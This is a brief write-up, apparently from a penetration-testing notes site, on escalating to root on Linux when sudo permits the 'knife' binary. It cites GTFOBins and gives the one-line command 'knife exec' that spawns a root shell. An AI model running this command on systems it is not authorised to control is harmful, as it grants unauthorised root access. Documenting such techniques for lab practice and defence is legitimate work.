---
icon: terminal
---

# Sudo (Knife) - Linux Privilege Escalation

By running `sudo -l`, the user can run the `knife` binary as root:

<div data-full-width="true"><figure><img src="../../.gitbook/assets/{0CD289DE-20E3-4A68-90F7-809556CDC11A}.png" alt=""><figcaption></figcaption></figure></div>

This binary is listed on GTFOBins as a privilege escalation vector.

{% embed url="https://gtfobins.github.io/gtfobins/knife/#sudo" %}

<figure><img src="../../.gitbook/assets/{C093739F-84FF-462F-9D70-48951E7337C1}.png" alt=""><figcaption></figcaption></figure>

**Exploitation**

Use the command above to get a root shell.

```bash
sudo /usr/bin/knife exec -E 'exec "/bin/sh"'
```

<figure><img src="../../.gitbook/assets/image (972).png" alt=""><figcaption></figcaption></figure>
